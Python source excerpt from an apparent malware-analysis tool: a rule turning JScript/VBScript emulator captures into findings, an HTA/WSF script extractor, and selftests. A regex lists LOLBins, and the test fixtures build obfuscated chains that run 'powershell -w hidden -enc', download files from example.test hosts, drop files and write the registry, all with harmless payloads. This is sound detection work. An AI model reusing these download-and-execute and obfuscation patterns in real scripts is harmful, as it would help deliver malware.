_EMU_RUN_BAD = re.compile(r"(?i)\b(?:powershell|pwsh|cmd(?:\.exe)?\s*/[ck]|mshta|rundll32|regsvr32|wscript|cscript|"
                          r"certutil|bitsadmin|msiexec|curl|schtasks)\b")
_EMU_DL_OBJ = re.compile(r"(?i)xmlhttp|winhttp|serverxmlhttp|adodb\.stream|internetexplorer|bits")


@finding_rule("emulated-behaviour", priority=41)
def _emu_rule_behaviour(ctx: Any) -> None:
    """What the JS/VBS emulators actually captured (process launches, downloads, file drops)."""
    vfn = service("layer_verified_local")
    for lyr in ctx.layers:
        emu = lyr.meta.get("emulation")
        if not isinstance(emu, dict):
            continue
        if vfn is not None:
            try:
                if not vfn(ctx, lyr):
                    continue
            except Exception:  # noqa: BLE001
                continue
        runs = [r for r in emu.get("runs") or [] if r]
        urls = [u for u in emu.get("urls") or [] if u]
        files = [f for f in emu.get("files") or [] if f]
        objs = " ".join(emu.get("objects") or [])
        bad = [r for r in runs if _EMU_RUN_BAD.search(r)]
        where = lyr.label()
        if bad:
            ctx.add_finding("emu_spawn_interpreter", "Launches a script interpreter / LOLBin (emulated)", "high",
                            30, "Emulation captured: " + bad[0][:200], ("T1059",), where, "execution")
        elif runs:
            ctx.add_finding("emu_spawn", "Starts a process (emulated)", "medium", 15,
                            "Emulation captured: " + runs[0][:200], ("T1059",), where, "execution")
        if urls and _EMU_DL_OBJ.search(objs):
            ctx.add_finding("emu_download", "Fetches remote content (emulated)", "high", 25,
                            "Emulation captured a request to " + defang(urls[0][:200]), ("T1105",), where,
                            "network")
        if files:
            ctx.add_finding("emu_file_drop", "Writes files to disk (emulated)", "medium", 12,
                            "Emulation captured a write to " + files[0][:200], ("T1105",), where, "persistence")
        if bad and urls and (files or _EMU_DL_OBJ.search(objs)):
            ctx.add_finding("download_execute", "Downloads and executes a remote payload", "critical", 45,
                            "Emulation: remote content is fetched, then an interpreter is launched",
                            ("T1105", "T1059"), where, "network")


# --- HTA / WSF script block extraction -------------------------------------

_SBX_LANG_MAP = {
    "jscript": "jscript", "javascript": "jscript", "js": "jscript", "ecmascript": "jscript",
    "jscript.compact": "jscript", "livescript": "jscript", "text/javascript": "jscript",
    "application/javascript": "jscript", "application/x-javascript": "jscript",
    "text/jscript": "jscript", "text/ecmascript": "jscript", "module": "jscript",
    "jscript.encode": "jse", "vbscript": "vbscript", "vbs": "vbscript", "text/vbscript": "vbscript",
    "vbscript.encode": "vbe", "text/vbscript.encode": "vbe", "text/jscript.encode": "jse",
}


def _hta_lang(value: str | None) -> str | None:
    if not value:
        return None
    v = value.strip().lower()
    if v in _SBX_LANG_MAP:
        return _SBX_LANG_MAP[v]
    if "vbscript.encode" in v:
        return "vbe"
    if "jscript.encode" in v:
        return "jse"
    if "vb" in v:
        return "vbscript"
    if "java" in v or "jscript" in v or "ecma" in v:
        return "jscript"
    return None


class _HtaScriptParser(HTMLParser):
    """Collect <script> blocks, inline event handlers and WSF jobs (never renders)."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.blocks: list[dict] = []
        self.handlers: list[dict] = []
        self.srcs: list[str] = []
        self.objects: list[dict] = []
        self.job = ""
        self._cur: dict | None = None
        self.first_lang: str | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        a = {k.lower(): (v or "") for k, v in attrs}
        if tag == "job":
            self.job = a.get("id", "") or f"job{len({b['job'] for b in self.blocks}) + 1}"
        if tag == "script":
            lang = _hta_lang(a.get("language")) or _hta_lang(a.get("type"))
            if a.get("src"):
                self.srcs.append(a["src"])
            self._cur = {"lang": lang, "parts": [], "job": self.job, "src": a.get("src", "")}
            return
        if tag == "object" and (a.get("progid") or a.get("classid")):
            self.objects.append({"id": a.get("id", ""), "progid": a.get("progid") or a.get("classid")})
        for k, v in a.items():
            if not v:
                continue
            if k.startswith("on") and len(k) > 2:
                lang = None
                code = v
                m = re.match(r"(?is)^\s*(javascript|jscript|vbscript|vbs)\s*:(.*)$", v)
                if m:
                    lang, code = _hta_lang(m.group(1)), m.group(2)
                self.handlers.append({"event": f"{tag}.{k}", "lang": lang, "code": code})
            elif k in ("href", "src", "action") and re.match(r"(?is)^\s*(javascript|vbscript)\s*:", v):
                m = re.match(r"(?is)^\s*(javascript|vbscript)\s*:(.*)$", v)
                if m:
                    self.handlers.append({"event": f"{tag}.{k}", "lang": _hta_lang(m.group(1)),
                                          "code": m.group(2)})

    def handle_endtag(self, tag: str) -> None:
        if tag == "script" and self._cur is not None:
            text = "".join(self._cur["parts"])
            text = re.sub(r"^\s*<!\[CDATA\[", "", text)
            text = re.sub(r"\]\]>\s*$", "", text)
            text = re.sub(r"^\s*<!--", "", text)
            text = re.sub(r"(//)?\s*-->\s*$", "", text)
            self._cur["text"] = text
            if text.strip():
                self.blocks.append(self._cur)
                if self.first_lang is None and self._cur["lang"]:
                    self.first_lang = self._cur["lang"]
            self._cur = None
        if tag == "job":
            self.job = ""

    def handle_data(self, data: str) -> None:
        if self._cur is not None:
            self._cur["parts"].append(data)


def hta_extract_scripts(text: str, is_wsf: bool = False) -> list[dict]:
    """Parse HTA/WSF/HTML text into script units ``{lang, code, name, job}``.

    Blocks of the same language (per WSF job) are concatenated because they
    share one global scope; encoded blocks stay separate; inline event handlers
    are appended to their language's unit so their functions run after load.
    """
    p = _HtaScriptParser()
    with contextlib.suppress(Exception):
        p.feed(text[: LIMITS["max_regex_input"]])
        p.close()
    if p._cur is not None and p._cur.get("parts"):
        p._cur["text"] = "".join(p._cur["parts"])
        p.blocks.append(p._cur)
    default = "jscript" if is_wsf else (p.first_lang or "jscript")
    units: dict[tuple[str, str], list[str]] = {}
    order: list[tuple[str, str]] = []
    out: list[dict] = []
    for i, b in enumerate(p.blocks):
        lang = b["lang"] or default
        code = b["text"]
        if "#@~^" in code and lang in ("jscript", "vbscript"):
            lang = "jse" if lang == "jscript" else "vbe"
        if lang in ("jse", "vbe"):
            out.append({"lang": lang, "code": code.strip(), "name": f"script_{i + 1}.{lang}", "job": b["job"]})
            continue
        key = (b["job"], lang)
        if key not in units:
            units[key] = []
            order.append(key)
        units[key].append(code)
    for h in p.handlers:
        lang = h["lang"] or default
        key = ("", lang) if ("", lang) in units or not order else (order[0][0], lang)
        if key not in units:
            units[key] = []
            order.append(key)
        sep = "\n" if lang != "jscript" else "\n;"
        units[key].append(f"{sep}{h['code']}{';' if lang == 'jscript' else ''}")
    for job, lang in order:
        joiner = "\n;\n" if lang == "jscript" else "\n"
        code = joiner.join(c.strip("\r\n") for c in units[(job, lang)])
        ext = {"jscript": "js", "vbscript": "vbs"}.get(lang, lang)
        out.append({"lang": lang, "code": code, "name": (f"{job}_" if job else "") + f"scripts.{ext}", "job": job})
    for s in p.srcs:
        out.append({"lang": None, "code": None, "name": "", "job": "", "src": s})
    for o in p.objects:
        out.append({"lang": None, "code": None, "name": "", "job": "", "object": o})
    return out


@extractor("hta-wsf-scripts", kinds=("hta", "wsf"), priority=40)
def _hta_extractor(ctx: Any, layer: Any) -> list[Child] | None:
    """Split HTA/WSF files into their script blocks (JScript/VBScript/encoded)."""
    text = layer.text
    is_wsf = layer.lang == "wsf" or bool(re.search(r"(?i)<\s*job\b|<\s*package\b", text))
    host = "wsf" if is_wsf else "hta"
    children: list[Child] = []
    for unit in hta_extract_scripts(text, is_wsf=is_wsf):
        if unit.get("src"):
            src = unit["src"]
            if re.match(r"(?i)^(https?|ftp)://", src):
                ctx.add_ioc("url", src, f"{layer.label()} <script src>", context="remote script reference")
            layer.notes.append(f"External script reference (not fetched): {src[:300]}")
            continue
        if unit.get("object"):
            layer.notes.append(f"Declared object: {unit['object'].get('id')} = {unit['object'].get('progid')}")
            continue
        code = unit["code"] or ""
        if not code.strip():
            continue
        meta = {"host": host}
        if unit["lang"] in ("jscript", "jse"):
            meta["js_mode"] = "browser" if host == "hta" else "wsh"
        label = LANG_LABELS.get(unit["lang"], unit["lang"])
        children.append(Child(code.encode("utf-8"), technique=f"{host.upper()} script block ({label})",
                              engine="hta-wsf-extractor", kind="script", lang=unit["lang"],
                              name=unit["name"], source=f"{layer.label()} <script>", meta=meta))
    return children or None


# --- selftests ---------------------------------------------------------------

def _jsemu_obf_chain_sample() -> str:
    """Benign multi-stage JS: _0x array + fromCharCode + eval layers -> Run(powershell -enc)."""
    ps = 'Write-Host "hello"'
    enc = base64.b64encode(ps.encode("utf-16-le")).decode()
    cmd = f"powershell -nop -w hidden -enc {enc}"
    inner = "var s=new ActiveXObject('WScript.Shell');s.Run(" + "String.fromCharCode(" + \
        ",".join(str(ord(c)) for c in cmd) + "),0,false);"
    stage2 = "eval(" + json.dumps(inner) + ");"
    parts = [stage2[i:i + 40] for i in range(0, len(stage2), 40)]
    arr = ",".join(json.dumps(p) for p in parts)
    return ("var _0x1a2b=[" + arr + "];(function(_0x3c,_0x4d){var _0x5e=function(_0x6f){while(--_0x6f)"
            "{_0x3c['push'](_0x3c['shift']());}};_0x5e(++_0x4d);}(_0x1a2b,0x0));"
            f"var _0xcode=_0x1a2b.slice(0,{len(parts)}).join('');"
            "this['ev'+'al'](_0xcode);")


@selftest("js emulator: multi-stage JS -> powershell -enc chain", "emulators")
def _st_jsemu_chain() -> None:
    code = _jsemu_obf_chain_sample()
    res = js_emulate(code)
    assert res["error"] is None, res["error"]
    assert any("powershell" in r and "-enc" in r for r in res["runs"]), res["runs"]
    assert any("WScript.Shell" in e for e in res["evals"]), res["evals"]
    ctx = AnalysisContext(code.encode(), "chain.js")
    try:
        layer = ctx.add_layer(code.encode())
        layer.kind, layer.lang = "script", "jscript"
        kids = _jsemu_engine(ctx, layer) or []
        assert any(k.lang == "powershell" and b'Write-Host "hello"' in k.data for k in kids), kids
        assert any(b"powershell" in k.data and b"-enc" in k.data for k in kids)
        ps_simplify = service("ps_simplify")
        run_analysis = service("run_analysis")
        if ps_simplify is not None and run_analysis is not None:
            rctx = run_analysis(code.encode(), "chain.js", AnalysisOptions())
            try:
                texts = [lyr.text for lyr in rctx.layers]
                assert any('Write-Host "hello"' in t for t in texts), "pipeline did not decode the PS stage"
            finally:
                with contextlib.suppress(Exception):
                    rctx.cleanup()
    finally:
        ctx.cleanup()


@selftest("js emulator: ActiveX mocks capture URL, file drop, Exec", "emulators")
def _st_jsemu_mocks() -> None:
    code = r"""
var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://example.test/a.txt", false); x.send();
var st = WScript.CreateObject("ADODB.Stream"); st.Type = 1; st.Open(); st.Write(x.responseBody);
st.SaveToFile("C:\\Users\\Public\\a.bin", 2); st.Close();
var fso = new ActiveXObject("Scripting.FileSystemObject");
var tmp = fso.GetSpecialFolder(2) + "\\x.vbs";
var f = fso.CreateTextFile(tmp, true); f.WriteLine('WScript.Echo "hello"'); f.Close();
var sh = new ActiveXObject("WScript.Shell");
sh.Exec("cmd /c echo hello"); sh.RegWrite("HKCU\\Software\\NPA\\x", "1");
var env = sh.ExpandEnvironmentStrings("%TEMP%");
new ActiveXObject("Shell.Application").ShellExecute("cmd.exe", "/c echo hi", "", "open", 0);
GetObject("winmgmts:root\\cimv2:Win32_Process").Create("calc.exe");
WScript.Echo(env); WScript.Quit(); WScript.Echo("not reached");
"""
    res = js_emulate(code)
    assert res["error"] is None, res["error"]
    assert "http://example.test/a.txt" in res["urls"]
    assert "cmd /c echo hello" in res["runs"] and "cmd.exe /c echo hi" in res["runs"] and "calc.exe" in res["runs"]
    paths = {f["path"]: base64.b64decode(f["data_b64"]) for f in res["files"]}
    assert any(p.endswith("x.vbs") and b'WScript.Echo "hello"' in d for p, d in paths.items()), paths
    assert res["output"] == [EMU_FAKE_ENV["TEMP"]], res["output"]
    assert any("RegWrite" in o for o in res["objects"])


@selftest("js emulator: Acrobat app.alert captured", "emulators")
def _st_jsemu_acrobat() -> None:
    res = js_emulate("app.alert('test'); this.submitForm('http://login.example.test/s'); "
                     "var f = this.getField('x'); util.printf('%s', f.value);", mode="acrobat")
    assert res["error"] is None, res["error"]
    assert "app.alert: test" in res["output"], res["output"]
    assert "http://login.example.test/s" in res["urls"]
    assert _jsemu_guess_mode("app.alert('test')") == "acrobat"


@selftest("js emulator: browser mode document.write / location", "emulators")
def _st_jsemu_browser() -> None:
    res = js_emulate("document.write('<script>eval(\"1\")</scr'+'ipt>'); window.location = 'http://example.test/x';"
                     "var e=document.createElement('script'); e.src='http://example.test/s.js';"
                     "setTimeout('var q = 1;', 100); setTimeout(function(){ WScript.Echo('t'); }, 5);", mode="browser")
    assert res["error"] is None, res["error"]
    assert any("<script>" in w for w in res["writes"])
    assert "http://example.test/x" in res["urls"] and "http://example.test/s.js" in res["urls"]
    assert "var q = 1;" in res["evals"] and "t" in res["output"]


@selftest("js emulator: Function / constructor / setTimeout string hooks", "emulators")
def _st_jsemu_hooks() -> None:
    res = js_emulate("new Function('a', 'return a+1')(1); [].constructor.constructor('return 2')();"
                     "(function(){}).constructor('var z=3')(); var s = String.fromCharCode(" +
                     ",".join(str(ord(c)) for c in "http://example.test/payload") + ");")
    assert res["error"] is None, res["error"]
    for needle in ("return a+1", "return 2", "var z=3"):
        assert needle in res["evals"], res["evals"]
    assert "http://example.test/payload" in res["urls"]


@selftest("js emulator: timeout on while(true) and memory cap", "emulators")
def _st_jsemu_limits() -> None:
    t0 = time.time()
    res = js_emulate("WScript.Echo('before'); while(true){}", timeout_s=1)
    assert res["error"] and "timeout" in res["error"], res["error"]
    assert res["output"] == ["before"] and time.time() - t0 < 8
    res = js_emulate("var a=[]; while(true){ a.push(new Array(100000).fill(7)); }", timeout_s=8, memory_mb=64)
    assert res["error"] and "memory" in res["error"], res["error"]
    res = js_emulate("this is not javascript(")
    assert res["error"] and "syntax" in res["error"]


@selftest("js emulator: JScript conditional compilation", "emulators")
def _st_jsemu_cc() -> None:
    code = "/*@cc_on @if (@_jscript_version >= 5) WScript.Echo('cc'); @else WScript.Echo('no'); @end @*/"
    res = js_emulate(code)
    assert res["output"] == ["cc"], (res, _jsemu_cc_preprocess(code))


def _jsemu_stride_sample(payload: str = 'WScript.Echo("hello")', n: int = 3) -> str:
    """Benign WSH sample: every-Nth-char string, stride from JScript ``new Error(1, N).description``,
    run through ``this["ev" + "al"]``."""
    junk = "".join(c + "xy"[: n - 1] for c in payload)
    return ("function loa(a){return a}; var e = loa(new Error(1," + str(n) + ")); var t = +e.description;\n"
            "var p1 = " + json.dumps(junk[: len(junk) // 2]) + "; var p2 = " + json.dumps(junk[len(junk) // 2:]) + ";\n"
            "var X = p1 + p2; var rrr = 'ev'; var out = ''; var arr = X['spl' + 'it']('');\n"
            "for (a = 0; a < arr.length; a += t) { out += arr[a]; }\n"
            "if (t == " + str(n) + ") { f = rrr + 'a'; } if (t == " + str(n) + ") { f += 'l'; }\n"
            "var g = this; var fn = g[f]; fn(out);\n")


@selftest("js emulator: JScript Error(number, description) semantics + this['ev'+'al']", "emulators")
def _st_jsemu_jscript_error() -> None:
    res = js_emulate(_jsemu_stride_sample())
    assert res["output"] == ["hello"], res
    assert 'WScript.Echo("hello")' in res["evals"], res["evals"]
    res = js_emulate("var e = new Error('boom'); WScript.Echo(e.number + '|' + e.description + '|' + e.message);"
                     "try { null.x; } catch (z) { WScript.Echo(String(z.number) + '|' + (z.description === z.message)); }"
                     "class Q extends Error {} WScript.Echo(String(new Q('q') instanceof Error));"
                     "Function('WScript.Echo(\"fn\")')();")
    assert res["output"] == ["0|boom|boom", "-2146823281|true", "true", "fn"], res
    # browser (plain JavaScript) keeps V8 semantics
    res = js_emulate("var e = new Error(1, 3); console.log(String(e.description) + '|' + e.message);", mode="browser")
    assert res["output"] == ["undefined|1"], res


@selftest("js emulator: HTTP GET retry loop captured, virtual Sleep, garbage eval dropped", "emulators")
def _st_jsemu_http_retry() -> None:
    code = ("var a = new ActiveXObject('MSXML2.XMLHTTP'); var base = 'https://login.' + 'example' + '.test/';\n"
            "for (var i = 1; i <= 5; i++) { try { a.open('GET', base + 'x', false); a.send(null); break; }"
            " catch (e) { WScript.Sleep(5000); } }\n"
            "var w = new ActiveXObject('WinHttp.WinHttpRequest.5.1'); w.Open('GET', base + 'y', false); w.Send();\n"
            "var k = a.responseText, o = '';\n"
            "for (var j = 0; j < 40; j++) o += String.fromCharCode((k.charCodeAt(j % k.length) * 7 + j) % 32 + 1);\n"
            "WScript.Echo(String(a.status) + ' ' + (a.responseText.length > 0) + ' ' + w.Status);\n"
            "try { eval(o); } catch (e) {}\n")
    t0 = time.monotonic()
    res = js_emulate(code)
    assert time.monotonic() - t0 < 20
    assert "https://login.example.test/x" in res["urls"] and "https://login.example.test/y" in res["urls"], res["urls"]
    assert res["output"] == ["200 true 200"], res
    assert res["http"] == 2 and res["dropped_evals"] == 1 and not res["evals"], res


@selftest("js emulator: parent global context lets an eval'd child run on its own", "emulators")
def _st_jsemu_context() -> None:
    parent = "var host = 'login.example.test'; var tag = 'x'; eval(\"var h = new ActiveXObject('MSXML2.XMLHTTP');" \
             " h.open('GET', 'https://' + host + '/' + tag, false); h.send();\");"
    res = js_emulate(parent)
    assert res["globals"].get("host") == "login.example.test" and len(res["evals"]) == 1, res
    alone = js_emulate(res["evals"][0])
    assert not alone["urls"], alone
    ctxed = js_emulate(res["evals"][0], context=_jsemu_context_js(res["globals"]))
    assert ctxed["urls"] == ["https://login.example.test/x"], ctxed


@selftest("hta/wsf: script block extraction", "emulators")
def _st_hta_extract() -> None:
    hta = ('<html><head><HTA:APPLICATION id="a"/><script type="text/javascript"><!--\nvar a = 1;\n//--></script>'
           '<script language="VBScript">Sub Window_OnLoad\nMsgBox "hello"\nEnd Sub</script>'
           '<script src="http://example.test/x.js"></script></head>'
           '<body onload="a = 2;"><a href="javascript:void(0)">x</a></body></html>')
    units = hta_extract_scripts(hta)
    langs = {u["lang"]: u for u in units if u.get("code")}
    assert "vbscript" in langs and 'MsgBox "hello"' in langs["vbscript"]["code"]
    assert "jscript" in langs and "var a = 1;" in langs["jscript"]["code"] and "a = 2;" in langs["jscript"]["code"]
    assert any(u.get("src") == "http://example.test/x.js" for u in units)
    wsf = ('<?xml version="1.0"?><package><job id="main"><script language="JScript"><![CDATA[\n'
           'WScript.Echo("hello");\n]]></script><script language="VBScript.Encode">#@~^AAAAAA==x^#~@'
           '</script></job></package>')
    units = hta_extract_scripts(wsf, is_wsf=True)
    js = [u for u in units if u["lang"] == "jscript"]
    assert js and js[0]["code"].strip() == 'WScript.Echo("hello");' and js[0]["job"] == "main", units
    assert any(u["lang"] == "vbe" for u in units)
    ctx = AnalysisContext(hta.encode(), "a.hta")
    try:
        layer = ctx.add_layer(hta.encode())
        layer.kind, layer.lang = "script", "hta"
        kids = _hta_extractor(ctx, layer) or []
        assert {k.lang for k in kids} == {"vbscript", "jscript"}
        assert all(k.meta.get("host") == "hta" for k in kids)
        assert any(i.value == "http://example.test/x.js" for i in ctx.iocs.values())
    finally:
        ctx.cleanup()


# --- research-round selftests (items 15, 16, 17) ------------------------------

def _jsr_test_sample(legacy: bool = False) -> str:
    """Benign obfuscator.io-style sample whose decoded behaviour is ``WScript.Echo("Message: hello")``."""
    final = ["4821abc", "77zz", "WScript", "Echo", "Message: ", "hello", "Shell"]
    final += [f"fill{i:02d}" for i in range(24 - len(final))]
    k = 5
    stored = final[-k:] + final[:-k]
    arr = ",".join("'" + s + "'" for s in stored)
    if legacy:
        return ("var _0x1234=[" + arr + "];(function(_0x1,_0x2){var _0x3=function(_0x4){while(--_0x4){"
                "_0x1['push'](_0x1['shift']());}};_0x3(++_0x2);}(_0x1234,0x5));"
                "var _0x5678=function(_0x1,_0x2){_0x1=_0x1-0x0;var _0x3=_0x1234[_0x1];return _0x3;};\n"
                "var _0x77=this[_0x5678('0x2')];_0x77[_0x5678('0x3')](_0x5678('0x4')+_0x5678('0x5'));\n")
    target = 4821 + 77 * 2
    return ("function _0x1a2b(){var _0x3c=[" + arr + "];_0x1a2b=function(){return _0x3c;};return _0x1a2b();}\n"
            "(function(_0x4d,_0x5e){var _0x6f=_0x7a,_0x8b=_0x4d();while(!![]){try{var _0x9c=parseInt(_0x6f(0x1a0))"
            "+parseInt(_0x6f(0x1a1))*0x2;if(_0x9c===_0x5e)break;else _0x8b['push'](_0x8b['shift']());}"
            "catch(_0xa){_0x8b['push'](_0x8b['shift']());}}}(_0x1a2b," + hex(target) + "));\n"
            "function _0x7a(_0xb,_0xc){var _0xd=_0x1a2b();return _0x7a=function(_0xe,_0xf){_0xe=_0xe-0x1a0;"
            "var _0x10=_0xd[_0xe];return _0x10;},_0x7a(_0xb,_0xc);}\n"
            "function _0x2c4f(_0x1,_0x2){return _0x7a(_0x2-0x10,_0x1);}\n"
            "var _0x51=_0x7a;\n"
            "var _0xobj={'aBcDe':function(_0x3,_0x4){return _0x3+_0x4;},'fGhIj':_0x51(0x1a5),"
            "'kLmNo':function(_0x5,_0x6){return _0x5(_0x6);}};\n"
            "var _0x77=this[_0x51(0x1a2)];var _0x88=_0xobj['kLmNo'](String,0x5);\n"
            "_0x77[_0x2c4f(0x0,0x1a3+0x10)](_0xobj['aBcDe'](_0x51(0x1a4),_0xobj.fGhIj));\n")


@selftest("emulators: obfuscator.io prelude resolver (item 15, modern + legacy)", "emulators")
def _st_jsr_prelude() -> None:
    if optional_import("py_mini_racer") is None:
        return
    for legacy in (False, True):
        src = _jsr_test_sample(legacy)
        toks = _jsr_tokenize(src)
        pre = _jsr_find_prelude(src, toks, _jsr_match(toks))
        assert pre and pre["rotate"], (legacy, pre)
        assert pre["array"] == ("_0x1234" if legacy else "_0x1a2b")
        assert pre["fetchers"] == (["_0x5678"] if legacy else ["_0x7a"]), pre
        out = js_resolve_strings(src)
        assert out != src and '"Message: hello"' in out and ".WScript" in out and ".Echo(" in out, out
        assert "prelude resolved and removed" in out and "_0x1a2b" not in out and "while" not in out, out
        before, after = js_emulate(src), js_emulate(out)
        assert before["output"] == after["output"] == ["Message: hello"], (before, after)
    # graph checks: an array with no fetcher, or too few strings, leaves the code alone
    lone = "var _0xaa=[" + ",".join(f"'s{i}'" for i in range(30)) + "];WScript.Echo(_0xaa[1]);"
    assert js_resolve_strings(lone) == lone
    small = _jsr_test_sample().replace("'fill16',", "", 1)
    small_toks = _jsr_tokenize(small)
    assert _jsr_array_strings(small_toks, _jsr_match(small_toks), 0, len(small_toks)) < 24
    assert js_resolve_strings("WScript.Echo('hello');") == "WScript.Echo('hello');"
    # a rotate loop that never matches must not hang: timeout -> unchanged
    hang = _jsr_test_sample().replace("0x136f", "0x1")
    assert js_resolve_strings(hang) == hang


@selftest("emulators: alias / wrapper / proxy-object inlining (item 16)", "emulators")
def _st_jsr_alias_proxy() -> None:
    src = _jsr_test_sample()
    toks = _jsr_tokenize(src)
    match = _jsr_match(toks)
    pre = _jsr_find_prelude(src, toks, match)
    assert pre is not None
    aliases, wrappers = _jsr_callables(src, toks, match, set(pre["fetchers"]), pre["spans"])
    assert aliases == {"_0x51": "_0x7a"} and list(wrappers) == ["_0x2c4f"], (aliases, wrappers)
    proxied = _jsr_proxies("var _0xp={'aB':function(a,b){return a+b;},'cD':'lit','eF':function(f,x){return f(x);}};"
                           "var r=_0xp['aB'](1,_0xp.cD);var q=_0xp.eF(String,0x5);")
    assert "(1 + 'lit')" in proxied and "String(0x5)" in proxied, proxied
    mutated = "var _0xp={'aB':'x'};_0xp['aB']='y';var r=_0xp.aB;"
    assert _jsr_proxies(mutated) == mutated
    assert _jsr_fold("var a='Mess'+'age'+\": \"+x;b['push'](1);c=!![];d=![];") == \
        'var a="Message: "+x;b.push(1);c=true;d=false;'
    assert _jsr_fold("var x=n*'a'+'b';") == "var x=n*'a'+'b';"
    if optional_import("py_mini_racer") is None:
        return
    out = js_resolve_strings(src)
    assert "_0x2c4f" not in out and "String(0x5)" in out and "var _0x51=void 0" in out, out


@selftest("emulators: behaviour-consistency check parent vs child (item 17)", "emulators")
def _st_bck() -> None:
    if optional_import("py_mini_racer") is None:
        return
    child = "var s=new ActiveXObject('WScript.Shell');s.Run('cmd /c echo hello');"
    parent = "eval(String.fromCharCode(" + ",".join(str(ord(c)) for c in child) + "));"
    other = child.replace("hello", "bye")
    more = child + "s.Run('cmd /c echo two');"
    p = emu_behaviour_trace(parent, "jscript")
    assert p is not None and p["runs"]["cmd /c echo hello"] == 1
    assert emu_compare_traces(p, emu_behaviour_trace(child, "jscript"), child) == "equal"
    assert emu_compare_traces(p, emu_behaviour_trace(other, "jscript"), other) == "differs"
    assert emu_compare_traces(p, emu_behaviour_trace(more, "jscript"), more) == "superset"
    assert emu_behaviour_trace("x", "powershell") is None
    ctx = AnalysisContext(parent.encode(), "p.js")
    try:
        root = ctx.add_layer(parent.encode())
        root.kind, root.lang = "script", "jscript"
        good = ctx.add_layer(child.encode(), parent=root, child=Child(
            child.encode(), technique="fromCharCode", engine="binref-test", kind="script", lang="jscript"))
        _bck_ingest(ctx, good)
        assert good.meta["behaviour_consistent"] == "equal" and good.meta["decode_confidence"] == "high"
        bad = ctx.add_layer(other.encode(), parent=root, child=Child(
            other.encode(), technique="bogus", engine="binref-test", kind="script", lang="jscript"))
        _bck_ingest(ctx, bad)
        assert bad.meta["behaviour_consistent"] == "differs" and bad.meta["decode_confidence"] == "low"
        assert any("behaves differently" in n for n in bad.notes)
        emu = ctx.add_layer(child.encode(), parent=root, child=Child(
            child.encode(), technique="eval", engine="js-emulator", kind="script", lang="jscript"))
        _bck_ingest(ctx, emu)
        assert "behaviour_consistent" not in emu.meta
        vb_parent = 'Execute "CreateObject(""WScript.Shell"").Run ""cmd /c echo hello"""'
        vb_child = 'CreateObject("WScript.Shell").Run "cmd /c echo hello"'
        vroot = ctx.add_layer(vb_parent.encode())
        vroot.kind, vroot.lang = "script", "vbscript"
        vkid = ctx.add_layer(vb_child.encode(), parent=vroot, child=Child(
            vb_child.encode(), technique="Execute", engine="binref-test", kind="script", lang="vbscript"))
        if service("vbs_emulate"):
            _bck_ingest(ctx, vkid)
            assert vkid.meta.get("behaviour_consistent") == "equal", vkid.meta
    finally:
        ctx.cleanup()


@selftest("emulators: resolver keeps tokens apart; emulated captures feed findings", "emulators")
def _st_emu_capture_rule() -> None:
    folded = _jsr_fold("function f(){return![]}function g(){return!![]}")
    assert "return false" in folded and "return true" in folded, folded
    assert _jsr_apply("a=b", [(2, 3, "c")]) == "a=c"
    assert _jsr_apply("typeof x", [(7, 8, "y")]) == "typeof y"
    ctx = AnalysisContext(b"x", "d.js")
    try:
        lyr = ctx.add_layer(b"var x;")
        lyr.kind, lyr.lang = "script", "jscript"
        lyr.meta["emulation"] = {
            "objects": ["CreateObject MSXML2.XMLHTTP", "CreateObject WScript.Shell"],
            "runs": ["powershell.exe -nop -ep bypass -file C:\\Temp\\a.ps1"],
            "urls": ["https://payload.example.test/a.ps1"], "files": ["C:\\Temp\\a.ps1"], "output": []}
        _emu_rule_behaviour(ctx)
        assert {"emu_spawn_interpreter", "emu_download", "emu_file_drop", "download_execute"} <= set(ctx.findings), \
            list(ctx.findings)
    finally:
        ctx.cleanup()
